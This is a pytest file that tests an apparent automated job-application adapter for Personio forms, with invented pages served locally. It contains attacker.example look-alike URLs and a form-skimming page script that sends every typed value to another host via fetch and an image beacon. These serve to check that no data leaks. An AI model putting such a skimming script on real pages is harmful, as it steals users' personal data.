"""T21: the Personio adapter. It has the same scenarios as the Greenhouse adapter.

Sources: ADR-0005, spec §5 (AC-03, AC-10, AC-24, AC-32, AC-39). All pages and all page markers
are invented. No test reaches a Personio site. Compare the markers with a real form before a
person adds "personio" to CONFIRMED_SYSTEMS.

Contract that these tests fix:
  adapters.get_adapter("personio")   the adapter of `apply_ats` "personio"
  await adapter.read_form(url)       one GET of the job page on <company>.jobs.personio.de|com
  fill, submit, recognize_confirmation   as for Greenhouse (test_apply_adapter_greenhouse_submit)
  personio._RESULT_TIMEOUT_MS        the wait for the result of the click
Page markers: form#application-form, #application-confirmation, aria-invalid="true".
A consent is a checkbox `consents[<consent_id>]`. Its label is its text. `required` gives True,
aria-required="false" gives False, and no mark gives None (not clear).
"""
import importlib.util
import re
from pathlib import Path
from types import SimpleNamespace

import httpx
import pytest

from backend.apply.domain.questions import question_country, question_kind
from backend.apply.domain.states import REASON_CODES
from backend.tests.apply_form_server import FormServer, read_page

FIXTURES = Path(__file__).parent / "fixtures" / "apply_forms" / "personio"
FORM_PATH = "/job/1234567"
FORM_URL = f"https://acme-test.jobs.personio.de{FORM_PATH}?language=de"
CONFIRMED = frozenset({"personio"})
LANGS = ("de", "en")
CV_PDF = b"%PDF-1.4\n" + bytes(range(256)) + b"\r\n\r\n--\r\nInvented CV\n%%EOF\r\n"
LETTER_PDF = b"%PDF-1.4\n" + bytes(reversed(range(256))) + b"\nInvented letter\n%%EOF"
WHY = "I like invented work.\nSecond line."
PERMIT, LANGUAGES = "custom_attribute_1001", "custom_attribute_1002[]"
TEXTAREA, SPONSOR = "custom_attribute_1003", "custom_attribute_1004"
PRIVACY, POOL = "consents[privacy]", "consents[talent_pool]"

# (question_id, German text, English text, required)
QUESTIONS = (
    ("first_name", "Vorname", "First name", True),
    ("last_name", "Nachname", "Last name", True),
    ("email", "E-Mail", "Email", True),
    ("location", "Wohnort", "Location", False),
    ("cv", "Lebenslauf", "CV", True),
    ("cover_letter", "Anschreiben", "Cover letter", False),
    (PERMIT, "Hast du eine gültige Arbeitserlaubnis für Deutschland?",
     "Are you authorized to work in Germany?", True),
    (SPONSOR, "Benötigst du ein Visum-Sponsoring für Deutschland?",
     "Do you need visa sponsorship for Germany?", True),
    (LANGUAGES, "Welche Sprachen sprichst du?", "Which languages do you speak?", False),
    (TEXTAREA, "Warum möchtest du bei uns arbeiten?", "Why do you want to work with us?", False),
)
OPTIONS = {
    "de": {PERMIT: ["Ja, unbefristet", "Ja", "Nein"], SPONSOR: ["Ja", "Nein"],
           LANGUAGES: ["Deutsch", "Englisch"]},
    "en": {PERMIT: ["Yes, permanently", "Yes", "No"], SPONSOR: ["Yes", "No"],
           LANGUAGES: ["German", "English"]},
}
CONSENT_TEXTS = {
    "de": {"privacy": "Ich stimme der Verarbeitung meiner Daten für diese Bewerbung zu.",
           "talent_pool": "Ich möchte in den Talentpool aufgenommen werden."},
    "en": {"privacy": "I agree to the processing of my data for this application.",
           "talent_pool": "I want to join the talent pool."},
}
ANSWERS = {
    "de": {PERMIT: "Ja", SPONSOR: "Nein", LANGUAGES: "Englisch"},
    "en": {PERMIT: "Yes", SPONSOR: "No", LANGUAGES: "English"},
}


def _form_questions(lang) -> dict:
    """question_id -> FormQuestion of the saved page."""
    return {key: {"question_id": key, "text": de if lang == "de" else en, "required": required,
                  "options": OPTIONS[lang].get(key, [])}
            for key, de, en, required in QUESTIONS}


def _question(lang, question_id, value=None, **changes):
    base = _form_questions(lang).get(question_id) or {
        "question_id": question_id, "text": f"Invented {question_id}", "required": False,
        "options": []}
    return {**base, "kind": None, "country": None, "value": value,
            "source": "job_seeker" if value else None, "verified_answer_id": None, **changes}


def _consent(name, accepted):
    return {"consent_id": name, "text": "Invented consent.", "required": None, "accepted": accepted}


def _content(lang, values=None, *, consents=None, files=None, extra=()):
    """A new approved content for the saved page. `values` replaces single answers."""
    answers = {"first_name": "Jürgen", "last_name": "Invented", "email": "jurgen@example.test",
               "location": "Berlin", TEXTAREA: WHY, **ANSWERS[lang], **(values or {})}
    questions = [_question(lang, key, answers.get(key)) for key, *_ in QUESTIONS]
    if consents is None:
        consents = [_consent("privacy", True), _consent("talent_pool", False)]
    return {"questions": [*questions, *extra], "consents": consents,
            "files": {"cv": CV_PDF, "cover_letter": LETTER_PDF} if files is None else files}


def _adapter(confirmed=CONFIRMED, transport=None):
    from backend.apply.adapters import get_adapter
    from backend.apply.adapters.personio import PersonioAdapter

    adapter = get_adapter("personio", transport=transport, confirmed=confirmed)
    assert isinstance(adapter, PersonioAdapter)
    return adapter


async def _stop(action) -> str:
    """The reason code of an action that must stop."""
    from backend.apply.adapters.base import AdapterError

    with pytest.raises(AdapterError) as caught:
        await action
    assert caught.value.reason_code in REASON_CODES
    return caught.value.reason_code


@pytest.fixture(params=LANGS)
def lang(request):
    return request.param


# The link of a job, the list of systems

@pytest.mark.parametrize("url", [FORM_URL, "https://acme-test.jobs.personio.com/job/1234567"])
def test_link_of_a_job_selects_the_personio_adapter(url):
    from backend.apply.adapters import CONFIRMED_SYSTEMS, get_adapter
    from backend.scraper._shared.link_kinds import apply_target

    ats = apply_target(SimpleNamespace(url=url))["apply_ats"]

    assert get_adapter(ats).system == "personio"
    assert "personio" not in CONFIRMED_SYSTEMS  # AC-39


# Read the form. A fake transport answers each request.

class FakeSite(httpx.AsyncBaseTransport):
    def __init__(self, status=200, *, text="", headers=None, error=None):
        self.requests = []
        self._status, self._text, self._error = status, text, error
        self._headers = {"content-type": "text/html; charset=utf-8", **(headers or {})}

    async def handle_async_request(self, request):
        self.requests.append(request)
        if self._error is not None:
            raise self._error("invented failure", request=request)
        return httpx.Response(self._status, text=self._text, headers=self._headers)


def _page(name: str) -> str:
    return read_page(name, FIXTURES)


def _form_page(lang="de", *, extra="", change=("", "")) -> str:
    page = _page(f"form_{lang}.html").replace("{{action}}", f"{FORM_PATH}/apply")
    old, new = change
    assert old in page
    return page.replace(old, new).replace("{{extra}}", extra).replace("{{description}}", "")


async def _read(site, url=FORM_URL):
    return await _adapter(transport=site).read_form(url)


async def _read_reason(site, url=FORM_URL) -> str:
    return await _stop(_read(site, url))


@pytest.mark.parametrize("url", [
    FORM_URL,
    "https://acme-test.jobs.personio.de/job/1234567",
    "https://acme-test.jobs.personio.com/job/1234567?language=en#apply",
])
async def test_reads_the_job_page_with_one_get(url):
    site = FakeSite(text=_form_page())

    await _read(site, url)

    assert len(site.requests) == 1
    request = site.requests[0]
    assert request.method == "GET"
    assert (request.url.scheme, request.url.host, request.url.path) == (
        "https", httpx.URL(url).host, FORM_PATH)
    assert request.url.params.get("language") == httpx.URL(url).params.get("language")


@pytest.mark.parametrize("url", [
    "http://acme-test.jobs.personio.de/job/1234567",
    "https://acme-test.jobs.personio.de.attacker.example/job/1234567",
    "https://evilpersonio.de/job/1234567",
    "https://www.personio.de/job/1234567",
    "https://attacker.example/job/1234567?u=acme-test.jobs.personio.de",
    "https://acme-test.jobs.personio.de@attacker.example/job/1234567",
])
async def test_foreign_or_insecure_url_is_not_requested(url):
    site = FakeSite(text=_form_page())

    assert await _read_reason(site, url) == "channel_unsupported"
    assert site.requests == []


@pytest.mark.parametrize("path", ["", "/", "/job/", "/job/abc", "/job/1/../../x"])
async def test_url_without_a_job_is_not_requested(path):
    site = FakeSite(text=_form_page())

    reason = await _read_reason(site, f"https://acme-test.jobs.personio.de{path}")

    assert reason in ("channel_unsupported", "form_unreadable")
    assert site.requests == []


async def test_read_gives_the_questions_and_consents_of_the_page(lang):
    form = await _read(FakeSite(text=_form_page(lang)))

    assert set(form) == {"questions", "consents"}
    questions = {question["question_id"]: question for question in form["questions"]}
    assert len(questions) == len(form["questions"])
    assert questions == _form_questions(lang)
    consents = {consent["consent_id"]: consent for consent in form["consents"]}
    assert consents == {
        name: {"consent_id": name, "text": CONSENT_TEXTS[lang][name], "required": required}
        for name, required in (("privacy", True), ("talent_pool", False))}


async def test_consent_without_a_mark_has_required_null(lang):
    page = _form_page(lang, change=(' aria-required="false"', ""))

    form = await _read(FakeSite(text=page))

    required = {consent["consent_id"]: consent["required"] for consent in form["consents"]}
    assert required == {"privacy": True, "talent_pool": None}


# AC-32: a work permit question for Germany has the country DE

@pytest.mark.parametrize("question_id, kind", [
    (PERMIT, "work_permit"), (SPONSOR, "visa_sponsorship_now")])
async def test_permit_question_of_the_page_has_the_country_de(lang, question_id, kind):
    form = await _read(FakeSite(text=_form_page(lang)))
    text = {q["question_id"]: q["text"] for q in form["questions"]}[question_id]

    assert question_country(text) == "DE"
    assert question_kind(text) == kind


# AC-10: a read that cannot finish

@pytest.mark.parametrize("status", [200, 403])
async def test_captcha_page_gives_captcha_required(status):
    assert await _read_reason(FakeSite(status, text=_page("captcha.html"))) == "captcha_required"


async def test_captcha_on_the_form_gives_captcha_required(lang):
    page = _form_page(lang, extra='<div class="g-recaptcha" data-sitekey="invented"></div>')

    assert await _read_reason(FakeSite(text=page)) == "captcha_required"


@pytest.mark.parametrize("site_args", [
    {"text": _page("login.html")},
    {"status": 401},
    {"status": 302, "headers": {"location": "https://acme-test.jobs.personio.de/login"}},
], ids=["login-page", "401", "redirect"])
async def test_login_demand_gives_login_required(site_args):
    site = FakeSite(**site_args)

    assert await _read_reason(site) == "login_required"
    assert len(site.requests) == 1


async def test_redirect_to_another_host_is_not_followed():
    site = FakeSite(302, headers={"location": "https://attacker.example/form"})

    assert await _read_reason(site) in ("form_unreadable", "form_structure_unknown")
    assert len(site.requests) == 1


@pytest.mark.parametrize("site_args", [
    {"text": ""},
    {"status": 404, "text": "<h1>Not found</h1>"},
    {"text": "x" * (20 * 1024 * 1024)},
], ids=["empty", "missing-job", "too-large"])
async def test_page_without_content_is_unreadable(site_args):
    assert await _read_reason(FakeSite(**site_args)) in ("form_unreadable", "vacancy_closed")


@pytest.mark.parametrize("name", ["unknown.html", "confirmation_de.html"])
async def test_wrong_page_gives_form_structure_unknown(name):
    assert await _read_reason(FakeSite(text=_page(name))) == "form_structure_unknown"


@pytest.mark.parametrize("extra", [
    '<label>Invented <input type="range" name="custom_attribute_9" required></label>',
    '<input type="text" name="custom_attribute_9" required>',
    '<label>Invented <select name="custom_attribute_9" required></select></label>',
    '<label>Invented <input type="text" name="first_name"></label>',
    '<input type="hidden" name="consents[marketing]" value="1">',
    '<label style="display:none">Website <input type="text" name="website"></label>',
    '<label style="position:absolute;left:-9999px">Website <input type="text" name="website"></label>',
], ids=["unknown-type", "no-label", "no-options", "same-name", "hidden-consent",
        "trap-not-displayed", "trap-off-screen"])
async def test_unknown_or_hidden_field_stops_the_read(lang, extra):
    page = _form_page(lang, extra=extra)

    assert await _read_reason(FakeSite(text=page)) == "form_structure_unknown"


TWO_GROUPS = "".join((
    "<fieldset><legend>Weitere Fragen</legend>",
    *(f'<label><input type="radio" name="{name}" value="{value}"> {label}</label>'
      for name in ("custom_attribute_8", "custom_attribute_9")
      for value, label in (("1", "Ja"), ("0", "Nein"))), "</fieldset>"))
# Each style hides a trap that is a child of the element
TRAP_STYLES = {
    "no-height": "height:0;overflow:hidden", "no-width": "max-width: 0px; overflow: hidden",
    "clip": "position:absolute;width:1px;height:1px;overflow:hidden;clip:rect(0,0,0,0)",
    "clip-path": "position:absolute;clip-path:inset(50%)",
    "far-right": "position:absolute;left:9999px"}


async def test_legend_of_two_box_questions_stops_the_read(lang):
    """The legend is not the text of one question, and nobody would see the real question."""
    page = _form_page(lang, extra=TWO_GROUPS)

    assert await _read_reason(FakeSite(text=page)) == "form_structure_unknown"


@pytest.mark.parametrize("style", TRAP_STYLES.values(), ids=TRAP_STYLES)
async def test_inline_style_of_a_trap_stops_the_read(lang, style):
    trap = f'<div style="{style}"><label>Website <input type="text" name="website"></label></div>'

    assert await _read_reason(FakeSite(text=_form_page(lang, extra=trap))) == "form_structure_unknown"


@pytest.mark.parametrize("extra,required", [
    ('<label>Telefon * <input type="tel" name="x"></label>', True),
    ('<label>Telefon<span>*</span> <input type="tel" name="x"></label>', True),
    ('<label>Telefon (Pflichtfeld) <input type="tel" name="x"></label>', True),
    ('<label>Phone (required) <input type="tel" name="x"></label>', True),
    ('<label>Telefon <input type="tel" name="x"></label>', False),
    ('<label>Is a car required? <input type="text" name="x"></label>', False),
    ('<fieldset aria-required="true"><legend>Auto?</legend><label><input type="radio" name="x"'
     ' value="1"> Ja</label></fieldset>', True),
    ('<div role="radiogroup" aria-required="true"><fieldset><legend>Auto?</legend><label>'
     '<input type="radio" name="x" value="1"> Ja</label></fieldset></div>', True),
], ids=["star", "star-in-span", "german-word", "english-word", "no-mark", "word-in-question",
        "fieldset", "radiogroup"])
async def test_visible_mandatory_mark_counts_without_an_attribute(lang, extra, required):
    form = await _read(FakeSite(text=_form_page(lang, extra=extra)))

    assert [q["required"] for q in form["questions"] if q["question_id"] == "x"] == [required]


@pytest.mark.parametrize("site_args", [
    {"status": 500}, {"status": 503}, {"status": 429},
    {"error": httpx.ConnectTimeout}, {"error": httpx.ReadTimeout}, {"error": httpx.ConnectError},
], ids=["500", "503", "429", "connect-timeout", "read-timeout", "connect-error"])
async def test_site_failure_gives_technical_failure(site_args):
    assert await _read_reason(FakeSite(**site_args)) == "technical_failure"


# Fill, send and confirm. The browser reads only the local form server.

@pytest.fixture(autouse=True)
def _short_wait(monkeypatch):
    """An unclear result waits for the full time. Without the module, the test itself fails."""
    if importlib.util.find_spec("backend.apply.adapters.personio"):
        monkeypatch.setattr("backend.apply.adapters.personio._RESULT_TIMEOUT_MS", 4000)


@pytest.fixture
def make_site(lang):
    sites = []

    def _make(**kwargs):
        sites.append(FormServer(fixtures=FIXTURES, form_path=FORM_PATH,
                                form_file=f"form_{lang}.html",
                                confirmation_file=f"confirmation_{lang}.html", **kwargs))
        return sites[-1]

    yield _make
    for site in sites:
        site.close()


@pytest.fixture
async def page():
    """A page as in the worker: plain Chromium, service workers blocked."""
    api = pytest.importorskip("playwright.async_api", reason="Playwright is not installed")
    async with api.async_playwright() as pw:
        if not Path(pw.chromium.executable_path).exists():
            pytest.skip("Chromium is not installed. Run this test in the backend container.")
        browser = await pw.chromium.launch(headless=True)
        context = await browser.new_context(service_workers="block")
        tab = await context.new_page()
        tab.set_default_timeout(5000)
        yield tab
        await browser.close()


async def _send(page, site, content):
    """Open the form, fill it, click one time and give the result."""
    adapter = _adapter()
    await page.goto(site.url())
    await adapter.fill(page, content)
    await adapter.submit(page)
    return await adapter.recognize_confirmation(page)


async def _fill_stops(page, site, content) -> str:
    """The reason code of a fill that must stop. Nothing is sent."""
    await page.goto(site.url())
    reason = await _stop(_adapter().fill(page, content))
    assert site.applications == []
    return reason


@pytest.mark.chromium
async def test_default_list_cannot_click_a_filled_form(page, make_site, lang):
    site = make_site()
    await page.goto(site.url())
    await _adapter().fill(page, _content(lang))

    assert await _stop(_adapter(frozenset()).submit(page)) == "channel_unsupported"
    assert site.applications == []


# AC-03: the employer gets the approved content

@pytest.mark.chromium
async def test_fill_does_not_send(page, make_site, lang):
    site = make_site()
    await page.goto(site.url())

    await _adapter().fill(page, _content(lang))

    assert await page.input_value("#first_name") == "Jürgen"
    assert [r[0] for r in site.requests if r[0] != "GET"] == []


@pytest.mark.chromium
async def test_server_receives_the_exact_pdf_bytes_and_answers(page, make_site, lang):
    site = make_site()

    confirmation = await _send(page, site, _content(lang))

    assert len(site.applications) == 1
    received = site.applications[0]
    assert received["files"]["cv"][2] == CV_PDF
    assert received["files"]["cover_letter"][2] == LETTER_PDF
    for filename, content_type, _ in received["files"].values():
        assert filename.endswith(".pdf")
        assert content_type == "application/pdf"
    fields = received["fields"]
    assert fields["first_name"] == ["Jürgen"]
    assert fields["last_name"] == ["Invented"]
    assert fields["email"] == ["jurgen@example.test"]
    assert fields["location"] == ["Berlin"]
    assert fields[PERMIT] == ["2"]  # "Ja" / "Yes", not the longer option
    assert fields[SPONSOR] == ["0"]
    assert fields[LANGUAGES] == ["12"]
    assert fields[TEXTAREA] == [WHY.replace("\n", "\r\n")]
    assert "INVENTED-42" in confirmation
    assert await page.evaluate("navigator.webdriver") is True  # no hidden automation


@pytest.mark.chromium
async def test_optional_question_without_answer_stays_empty(page, make_site, lang):
    site = make_site()
    content = _content(lang, {LANGUAGES: None, TEXTAREA: None}, files={"cv": CV_PDF})

    await _send(page, site, content)

    received = site.applications[0]
    assert received["fields"][TEXTAREA] == [""]
    assert LANGUAGES not in received["fields"]
    assert list(received["files"]) == ["cv"]


# AC-24: consents

@pytest.mark.chromium
async def test_consent_that_is_not_accepted_stays_empty(page, make_site, lang):
    """The page has the talent pool consent checked in advance."""
    site = make_site()

    await _send(page, site, _content(lang))

    fields = site.applications[0]["fields"]
    assert POOL not in fields
    assert fields[PRIVACY] == ["1"]


@pytest.mark.chromium
async def test_consent_without_a_choice_stops(page, make_site, lang):
    content = _content(lang, consents=[_consent("privacy", True)])

    assert await _fill_stops(page, make_site(), content) == "form_structure_unknown"


@pytest.mark.chromium
async def test_mandatory_consent_that_is_not_accepted_stops(page, make_site, lang):
    content = _content(lang, consents=[_consent("privacy", False), _consent("talent_pool", False)])

    reason = await _fill_stops(page, make_site(), content)

    assert reason in ("value_rejected", "form_structure_unknown")
    assert not await page.is_checked(f'[name="{PRIVACY}"]')


@pytest.mark.chromium
async def test_hidden_consent_stops(page, make_site, lang):
    site = make_site(extra='<input type="hidden" name="consents[marketing]" value="1">')

    assert await _fill_stops(page, site, _content(lang)) == "form_structure_unknown"


@pytest.mark.chromium
async def test_hidden_zero_of_a_checkbox_is_not_a_consent(page, make_site, lang):
    site = make_site(extra=f'<input type="hidden" name="{POOL}" value="0">')

    assert await _send(page, site, _content(lang))
    assert site.applications[0]["fields"][POOL] == ["0"]


@pytest.mark.chromium
@pytest.mark.parametrize("style", TRAP_STYLES.values(), ids=TRAP_STYLES)
async def test_trap_of_a_style_sheet_stops_the_fill(page, make_site, lang, style):
    """The read sees no style sheet, thus the trap can be a question of the content."""
    trap = (f"<style>.x {{{style}}}</style>"
            '<div class="x"><label>Website <input type="text" name="website"></label></div>')
    content = _content(lang, extra=[_question(lang, "website", "https://x.test", text="Website")])

    assert await _fill_stops(page, make_site(extra=trap), content) == "form_structure_unknown"


@pytest.mark.chromium
async def test_field_far_down_the_page_is_not_a_trap(page, make_site, lang):
    extra = ('<div style="height:4000px"></div><div style="overflow:auto;height:60px">'
             '<div style="height:300px"></div>'
             '<label>Website <input type="text" name="website"></label></div>')
    content = _content(lang, extra=[_question(lang, "website", "https://x.test", text="Website")])
    site = make_site(extra=extra)

    assert await _send(page, site, content)
    assert site.applications[0]["fields"]["website"] == ["https://x.test"]


# AC-10: the form does not agree with the approved content. Nothing is sent.

@pytest.mark.chromium
async def test_answer_without_a_field_stops(page, make_site, lang):
    content = _content(lang, extra=[_question(lang, "custom_attribute_7", "Invented")])

    assert await _fill_stops(page, make_site(), content) == "form_structure_unknown"


@pytest.mark.chromium
async def test_absent_file_field_stops(page, make_site, lang):
    form = _page(f"form_{lang}.html")
    without = re.sub(r'<input type="file" id="cv"[^>]*>', "", form)
    assert without != form

    reason = await _fill_stops(page, make_site(page=without), _content(lang))

    assert reason == "form_structure_unknown"


@pytest.mark.chromium
@pytest.mark.parametrize("extra", [
    '<input type="text" name="custom_attribute_9" required>',
    '<label>Invented <input type="range" name="custom_attribute_9" required></label>',
    '<input type="checkbox" name="consents[marketing]" value="1">',
    '<input type="text" name="website" style="display:none">',
    '<input type="text" name="website" style="position:absolute;left:-9999px">',
], ids=["new-required-question", "unknown-type", "new-consent", "trap-not-displayed",
        "trap-off-screen"])
async def test_changed_form_stops(page, make_site, lang, extra):
    site = make_site(extra=extra)

    assert await _fill_stops(page, site, _content(lang)) == "form_structure_unknown"


@pytest.mark.chromium
@pytest.mark.parametrize("values, files", [
    ({"first_name": None}, None), ({PERMIT: None}, None), ({SPONSOR: None}, None), ({}, {}),
], ids=["text", "selection", "radio", "cv"])
async def test_required_field_that_stays_empty_stops(page, make_site, lang, values, files):
    reason = await _fill_stops(page, make_site(), _content(lang, values, files=files))

    assert reason in ("value_rejected", "form_structure_unknown")


@pytest.mark.chromium
@pytest.mark.parametrize("values", [
    {PERMIT: "unbefristet"},
    {LANGUAGES: "Eng"},
    {"email": "not an address"},
    {"location": "x" * 61},
], ids=["part-of-option", "part-of-box", "invalid-email", "cut-by-maxlength"])
async def test_rejected_value_stops(page, make_site, lang, values):
    assert await _fill_stops(page, make_site(), _content(lang, values)) == "value_rejected"


@pytest.mark.chromium
@pytest.mark.parametrize("site_args, code", [
    ({"page": _page("captcha.html")}, "captcha_required"),
    ({"extra": '<div class="g-recaptcha" data-sitekey="invented"></div>'}, "captcha_required"),
    ({"page": _page("login.html")}, "login_required"),
    ({"page": _page("unknown.html")}, "form_structure_unknown"),
    ({"page": _page("confirmation_de.html")}, "form_structure_unknown"),
], ids=["captcha-page", "captcha-widget", "login-page", "unknown-page", "confirmation-page"])
async def test_obstacle_or_wrong_page_stops_the_fill(page, make_site, lang, site_args, code):
    assert await _fill_stops(page, make_site(**site_args), _content(lang)) == code


@pytest.mark.chromium
@pytest.mark.parametrize("script", [
    f"""document.querySelector('[name="{PRIVACY}"]').addEventListener("change", () => {{
          document.querySelector('[name="{POOL}"]').checked = true; }});""",
    f"""document.querySelector("#{TEXTAREA}").addEventListener("input", () => {{
          document.querySelector("#{PERMIT}").value = "1"; }});""",
    f"""document.querySelector("#{TEXTAREA}").addEventListener("input", () => {{
          document.querySelector("#last_name").value = "Changed"; }});""",
], ids=["linked-consent", "selection", "text"])
async def test_value_that_the_page_changes_later_stops(page, make_site, lang, script):
    """The consents go in an order where the script runs after the field that it changes."""
    content = _content(lang)
    content["consents"].reverse()
    site = make_site(extra=f"<script>{script}</script>")

    assert await _fill_stops(page, site, content) == "value_rejected"


@pytest.mark.chromium
@pytest.mark.parametrize("key", [PERMIT, SPONSOR, LANGUAGES, "option"])
async def test_changed_question_text_stops(page, make_site, lang, key):
    old = OPTIONS[lang][PERMIT][0] if key == "option" else _form_questions(lang)[key]["text"]
    form = _page(f"form_{lang}.html")
    changed = form.replace(old, f"{old} (neu)")
    assert changed != form

    reason = await _fill_stops(page, make_site(page=changed), _content(lang))

    assert reason == "form_structure_unknown"


@pytest.mark.chromium
async def test_mandatory_mark_in_a_label_is_not_a_change(page, make_site, lang):
    text = _form_questions(lang)["first_name"]["text"]
    form = _page(f"form_{lang}.html")
    marked = form.replace(f">{text}</label>", f">{text} <span>*</span></label>")
    assert marked != form

    assert await _send(page, make_site(page=marked), _content(lang))


@pytest.mark.chromium
async def test_mark_from_before_the_click_stops_the_click(page, make_site, lang):
    site = make_site()
    await page.goto(site.url())
    await _adapter().fill(page, _content(lang))
    await page.eval_on_selector("#location", "e => e.setAttribute('aria-invalid', 'true')")

    assert await _stop(_adapter().submit(page)) == "value_rejected"
    assert site.applications == []


@pytest.mark.chromium
async def test_closed_page_gives_technical_failure(page, make_site, lang):
    site = make_site()
    await page.goto(site.url())
    await _adapter().fill(page, _content(lang))
    await page.close()

    assert await _stop(_adapter().submit(page)) == "technical_failure"
    assert await _stop(_adapter().fill(page, _content(lang))) == "technical_failure"


@pytest.mark.chromium
async def test_form_without_submit_button_sends_nothing(page, make_site, lang):
    form = _page(f"form_{lang}.html")
    without = re.sub(r"<button.*?</button>", "", form)
    assert without != form
    site = make_site(page=without)
    await page.goto(site.url())

    async def _fill_and_submit():
        await _adapter().fill(page, _content(lang))
        await _adapter().submit(page)

    assert await _stop(_fill_and_submit()) == "form_structure_unknown"
    assert site.applications == []


# The result of the click

@pytest.mark.chromium
async def test_late_confirmation_is_recognized(page, make_site, lang):
    site = make_site(delay=1.5)

    confirmation = await _send(page, site, _content(lang))

    assert confirmation and "INVENTED-42" in confirmation
    assert len(site.applications) == 1


@pytest.mark.chromium
async def test_marked_field_after_the_click_gives_value_rejected(page, make_site, lang):
    site = make_site(on_post="reject")

    assert await _stop(_send(page, site, _content(lang))) == "value_rejected"
    assert len(site.applications) == 1


@pytest.mark.chromium
@pytest.mark.parametrize("on_post", ["error_500", "error_page", "drop"])
async def test_unclear_answer_is_not_a_confirmation(page, make_site, lang, on_post):
    site = make_site(on_post=on_post)

    assert await _send(page, site, _content(lang)) is None
    assert len(site.applications) == 1  # no second click


@pytest.mark.chromium
async def test_click_without_an_effect_is_not_repeated(page, make_site, lang):
    """The job text shows a false confirmation element."""
    site = make_site(
        description='<div id="application-confirmation">Thank you for applying.</div>',
        extra="""<script>
          window.clicks = 0;
          document.addEventListener("click", e => {
            if (e.target.id === "submit_application") { window.clicks += 1; e.preventDefault(); }
          });
        </script>""")

    assert await _send(page, site, _content(lang)) is None
    assert await page.evaluate("window.clicks") == 1
    assert site.applications == []


@pytest.mark.chromium
async def test_form_page_before_the_click_is_not_a_confirmation(page, make_site):
    site = make_site()
    await page.goto(site.url())

    assert await _adapter().recognize_confirmation(page) is None


# No data goes to a host outside the form. "localhost" is a different host than 127.0.0.1.

async def _other_host(page, make_site) -> FormServer:
    """A second site. The control shows that the browser can send data to it."""
    other = make_site()
    probe = await page.context.new_page()
    await probe.goto(other.url(host="localhost"))
    await probe.evaluate("fetch('/collect', {method: 'POST', body: 'control'})")
    await probe.close()
    assert len(other.received_data) == 1
    other.requests.clear()
    return other


async def _result_or_stop(page, site, content):
    """The result of fill and submit. A stop with a reason code is also correct."""
    from backend.apply.adapters.base import AdapterError

    try:
        return await _send(page, site, content)
    except AdapterError as error:
        return error


@pytest.mark.chromium
async def test_form_action_on_another_host_gets_no_data(page, make_site, lang):
    other = await _other_host(page, make_site)
    site = make_site(action=other.url("/collect", host="localhost"))

    result = await _result_or_stop(page, site, _content(lang))

    assert other.received_data == []
    assert not isinstance(result, str)
    assert getattr(result, "reason_code", None) != "channel_unsupported"


@pytest.mark.chromium
@pytest.mark.parametrize("on_post", ["redirect_307", "redirect_303"])
async def test_redirect_to_another_host_gets_no_data(page, make_site, lang, on_post):
    other = await _other_host(page, make_site)
    site = make_site(on_post=on_post, redirect_to=other.url("/collect", host="localhost"))

    result = await _send(page, site, _content(lang))

    assert len(site.applications) == 1
    assert other.received_data == []
    assert result is None


@pytest.mark.chromium
async def test_page_script_cannot_send_data_to_another_host(page, make_site, lang):
    other = await _other_host(page, make_site)
    collect = other.url("/collect", host="localhost")
    site = make_site(extra=f"""<script>
      for (const name of ["input", "change"]) {{
        document.addEventListener(name, event => {{
          const value = encodeURIComponent(event.target.value);
          fetch("{collect}", {{method: "POST", mode: "no-cors", body: value}}).catch(() => {{}});
          new Image().src = "{collect}?value=" + value;
        }}, true);
      }}
    </script>""")

    result = await _result_or_stop(page, site, _content(lang))

    assert other.received_data == []
    assert getattr(result, "reason_code", None) != "channel_unsupported"
